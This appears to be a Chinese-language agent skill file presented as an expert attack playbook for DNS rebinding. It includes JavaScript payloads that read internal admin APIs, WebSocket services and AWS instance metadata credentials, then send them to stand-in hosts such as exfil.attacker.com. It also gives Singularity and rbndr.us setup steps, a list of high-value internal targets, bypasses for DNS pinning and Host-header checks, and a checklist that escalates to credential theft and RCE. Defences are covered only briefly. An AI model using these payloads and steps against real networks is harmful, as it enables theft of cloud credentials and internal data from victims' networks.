---
name: dns-rebinding-attacks
description: >-
  DNS 重绑定——测试依赖 DNS 解析做源检查的应用时用。
category: system
layer: technique
tags: [technique, system, dns, rebinding]
---

# 技能：DNS 重绑定 — 专家攻击剧本

> **加载判据**：通过 DNS 操纵绕过同源策略的专家级 DNS 重绑定技术。

## 1. 核心原理

浏览器的同源策略绑定 `协议 + 主机 + 端口`。**主机**在连接时通过 DNS 解析。如果攻击者控制 `attacker.com` 的 DNS 服务器，他们可以：

1. 首次解析 → 攻击者 IP（提供恶意 JS）
2. 第二次解析 → 内部 IP（受害者网络）
3. 浏览器认为两个响应同源（`attacker.com`）
4. 恶意 JS 读取内部服务的响应

```
受害者访问 attacker.com
        │
        ▼
DNS 查询：attacker.com → 1.2.3.4（攻击者服务器）
浏览器从 1.2.3.4 加载恶意 JS
        │
        ▼
TTL 过期（或强制刷新）
        │
        ▼
JS 向 attacker.com 触发新请求
DNS 查询：attacker.com → 192.168.1.1（内部目标）
浏览器以 "attacker.com" 源向 192.168.1.1 发送请求
        │
        ▼
JS 读取响应 —— 满足同源策略
将数据外带到攻击者的另一个端点
```

**关键洞察**：SOP 检查的是主机名字符串，而非解析后的 IP。DNS 可以在同一主机名背后改变 IP。
## 2. TTL 操纵

### DNS 服务器配置

攻击者为其域名运行一个权威 DNS 服务器，交替返回响应：

| 查询 # | 响应 | TTL |
|---|---|---|
| 第 1 次 | 攻击者 IP（如 `1.2.3.4`） | 0 |
| 第 2 次及以后 | 目标内部 IP（如 `192.168.1.1`） | 0 |

TTL=0 告诉解析器不要缓存结果，强制下次连接时重新解析。

### 浏览器 DNS 缓存现实

浏览器维护自己的 DNS 缓存，会**忽略低 TTL**：

| 浏览器 | 内部 DNS 缓存 | 绕过手法 |
|---|---|---|
| Chrome | 约 60 秒最短 | 等待 60 秒；或使用多个子域名 |
| Firefox | 约 60 秒（network.dnsCacheExpiration） | 可在 about:config 调整 |
| Safari | 因版本而异 | 通常缓存更短 |
| Edge（Chromium） | 与 Chrome 相同（约 60 秒） | 与 Chrome 相同的手法 |

### 绕过策略

```
1. 多条 A 记录技巧：
   - 在单个 DNS 响应中同时返回攻击者 IP 和目标 IP
   - 浏览器先尝试第一个 IP；若连接失败 → 回退到第二个
   - 初始页面加载后阻断攻击者 IP → 强制回退到内部 IP
   
2. 子域名洪泛：
   - 使用唯一子域名：a1.rebind.attacker.com、a2.rebind.attacker.com...
   - 每个子域名获得全新的 DNS 解析（无缓存命中）
   
3. Service worker 刷新：
   - 注册 service worker 拦截并延迟请求
   - 等到 fetch 执行时，DNS 缓存已过期
```## 3. 攻击变体

### 3.1 经典 HTTP 重绑定

目标：内部 Web 服务（管理后台、REST API）

```javascript
// 由 attacker.com 提供（首次 DNS 解析 → 攻击者 IP）
async function exploit() {
    // 等待 DNS 缓存过期
    await sleep(65000); // Chrome 需 >60s
    
    // 此请求现在解析到内部 IP
    const resp = await fetch('http://attacker.com:8080/api/admin/users');
    const data = await resp.text();
    
    // 外带到另一个攻击者端点
    navigator.sendBeacon('https://exfil.attacker.com/log', data);
}
```

### 3.2 WebSocket 重绑定

WebSocket 连接在 DNS 重绑定后依然保持。先建立 WS，再重绑定：

```javascript
// 重绑定后，WebSocket 连接到内部服务
const ws = new WebSocket('ws://attacker.com:9090/ws');
ws.onopen = () => {
    ws.send('{"action":"dump_config"}');
};
ws.onmessage = (e) => {
    fetch('https://exfil.attacker.com/ws-data', {
        method: 'POST',
        body: e.data
    });
};
```

### 3.3 检查时到使用时（TOCTOU）

在请求时校验 DNS 但复用连接的服务端应用：

```
1. 应用收到 URL：http://attacker.com/callback
2. 服务器解析 attacker.com → 1.2.3.4（公网 IP）→ 通过校验
3. 服务器打开连接 / 跟随重定向
4. DNS 变更：attacker.com → 169.254.169.254
5. 连接复用或重定向命中内部 IP
```

这是与 SSRF 的混合形式——重绑定发生在服务器的解析器中。

### 3.4 多条 A 记录（最快变体）

```
attacker.com 的 DNS 响应：
  A  1.2.3.4       （攻击者 —— 提供 JS）
  A  192.168.1.1   （目标 —— 内部服务）
  
1. 浏览器连接到 1.2.3.4，加载带 JS 的页面
2. 攻击者防火墙阻断受害者到 1.2.3.4 的后续连接
3. JS 向 attacker.com 发出新请求
4. 浏览器尝试 1.2.3.4 → 连接被拒绝
5. 回退到 192.168.1.1 → 仍是同源
6. 响应可被 JS 读取
```## 4. 高价值目标

| 目标 | 端口 | 原因 |
|---|---|---|
| 云元数据 | `169.254.169.254:80` | AWS/GCP/Azure 实例凭据、token |
| Docker API | `172.17.0.1:2375` | 创建容器、挂载主机文件系统 → RCE |
| Kubernetes API | `10.96.0.1:443/6443` | 创建 Pod、读取 secret |
| 内部管理后台 | 各种 | 路由器配置、NAS、打印机、SCADA |
| IoT 设备 | `192.168.x.x:80/443` | 摄像头画面、智能家居控制 |
| Elasticsearch | `*:9200` | 数据外带、索引操纵 |
| Redis | `*:6379` | 数据读取、设置配置以实现 RCE |
| Consul/etcd | `*:8500/2379` | 服务发现、secret 存储 |

### 云元数据专题

```javascript
// 通过重绑定获取 AWS 元数据
fetch('http://attacker.com/latest/meta-data/iam/security-credentials/')
    .then(r => r.text())
    .then(role => {
        return fetch(`http://attacker.com/latest/meta-data/iam/security-credentials/${role}`);
    })
    .then(r => r.json())
    .then(creds => {
        navigator.sendBeacon('https://exfil.attacker.com/', JSON.stringify(creds));
    });
// 重绑定后，attacker.com 解析到 169.254.169.254
// 浏览器发送 Host: attacker.com，但 IMDSv1 不检查 Host 头
```

**IMDSv2 防御**：要求 PUT 请求提供 `X-aws-ec2-metadata-token` 头。在 `no-cors` 模式下，重绑定无法轻易为初始 token 请求设置自定义头。
## 5. 工具

| 工具 | 用途 | URL |
|---|---|---|
| **Singularity** | 完整的 DNS 重绑定攻击框架 | github.com/nccgroup/singularity |
| **rbndr.us** | 快速重绑定 DNS 服务（IP 对放在子域名中） | rbndr.us |
| **whonow** | 动态 DNS 重绑定服务器 | github.com/taviso/whonow |
| **dnsrebinder** | 用于重绑定的最小 Python DNS 服务器 | 自定义 / 各种仓库 |

### Singularity 快速开始

```bash
# 克隆并运行
git clone https://github.com/nccgroup/singularity
cd singularity
go build -o singularity cmd/singularity-server/main.go

# 从攻击者 IP 重绑定到目标 IP 启动
./singularity -DNSRebindStrategy round-robin \
    -ResponseIPAddr 1.2.3.4 \
    -RebindingFn sequential \
    -ResponseReboundIPAddr 192.168.1.1
```

### rbndr.us（零配置）

```
格式：<hex-ip1>.<hex-ip2>.rbndr.us
示例：7f000001.c0a80101.rbndr.us
  → 在 127.0.0.1 与 192.168.1.1 之间交替
  
将 IP 转换为十六进制：
  192.168.1.1 → c0.a8.01.01 → c0a80101
  127.0.0.1   → 7f.00.00.01 → 7f000001
```## 6. DNS 重绑定 vs. SSRF

| 方面 | DNS 重绑定 | SSRF |
|---|---|---|
| 执行上下文 | 客户端（浏览器） | 服务端 |
| 绕过的对象 | 同源策略 | 网络访问控制 |
| 攻击者控制 | DNS 解析 | 服务器发送的 URL/请求 |
| 需要 | 受害者访问攻击者页面 | 存在漏洞的服务端 fetch |
| 内部访问借助 | 受害者网络中的浏览器 | 服务器的网络位置 |
| 凭据携带 | 自动带上浏览器 cookie | 无用户凭据 |
| 协议支持 | HTTP/WS（受浏览器限制） | 任意协议（gopher、file 等） |

**关键区别**：DNS 重绑定利用**受害者的浏览器**作为跳板点，因此它以**受害者的 cookie/凭据**访问从**受害者网络**可见的服务。
## 7. 防御与防御绕过

### 常见防御

| 防御 | 工作原理 |
|---|---|
| DNS 固定（DNS pinning） | 浏览器/解析器缓存 DNS 并拒绝重新解析 |
| Host 头校验 | 服务器拒绝 Host 头不符预期的请求 |
| 网络分段 | 内部服务无法从浏览器网络访问 |
| 私有网络访问（PNA） | Chrome 的提案：对发往私有 IP 的请求做预检 |
| 内部服务认证 | 内部服务需要认证，而非仅靠网络可达 |

### 防御绕过技术

```
DNS pinning 绕过：
├── 多条 A 记录 → 连接失败强制回退
├── 每个请求使用不同子域名 → 无缓存命中
├── 等待缓存过期（Chrome：60 秒）
└── 通过 CNAME 链重绑定（更难固定）

Host 头校验绕过：
├── 内部服务可能根本不检查 Host 头
├── 默认配置接受 Host: attacker.com
├── 基于 IP 的虚拟主机不检查 Host
└── 通配符 vhost 配置

私有网络访问（PNA）绕过：
├── PNA 仅 Chrome 支持（截至 2024 年），且仅部分强制
├── WebSocket 连接可能不触发预检
├── HTTPS → HTTP 降级场景
└── 非浏览器客户端不受影响
```## 8. 决策树

```
想从受害者的浏览器访问内部服务？
│
├── 能让受害者访问你的页面吗？
│   ├── 能 → DNS 重绑定可行
│   │   │
│   │   ├── 目标是什么？
│   │   │   ├── HTTP 服务 → 经典重绑定（§3.1）
│   │   │   ├── WebSocket 服务 → WS 重绑定（§3.2）
│   │   │   └── 云元数据 → 元数据外带（§4）
│   │   │
│   │   ├── 担心浏览器缓存？
│   │   │   ├── Chrome → 等待 60 秒或使用多个子域名
│   │   │   ├── Firefox → 等待 60 秒或调整 dnsCacheExpiration
│   │   │   └── 使用多条 A 记录技术即时重绑定
│   │   │
│   │   ├── 目标检查 Host 头？
│   │   │   ├── 是 → 单靠重绑定无效
│   │   │   │   └── 改为检查 SSRF（../ssrf-server-side-request-forgery/）
│   │   │   └── 否 → 继续重绑定
│   │   │
│   │   └── 需要凭据？
│   │       ├── 浏览器自动发送 cookie → 若 same-site 允许则可行
│   │       └── 需要自定义认证头 → 有限（no-cors 不会发送自定义头）
│   │
│   └── 否 → DNS 重绑定不适用
│       └── 若存在服务端 fetch，考虑 SSRF
│
└── 这是服务端 DNS 校验绕过吗？（TOCTOU）
    ├── 是 → 混合方案（§3.3）
    │   └── 用 DNS 重绑定绕过 IP 校验的 SSRF
    └── 否 → 改为查看 ../ssrf-server-side-request-forgery/
```## 9. 实战利用检查清单

```
□ 搭建 DNS 重绑定基础设施（Singularity / rbndr.us / 自建）
□ 识别目标内部服务（如可能，从受害者上下文做端口扫描）
□ 确定目标浏览器的 DNS 缓存时长
□ 选择重绑定变体（经典 / 多 A 记录 / 子域名洪泛）
□ 先用无害的内部端点测试（例如路由器上的 /）
□ 验证重绑定后同源读取是否生效
□ 升级：云元数据 → 凭据、Docker API → RCE、管理后台 → 配置
□ 记录：attacker.com 的 DNS 配置、JS payload、重绑定时序、外带数据
```
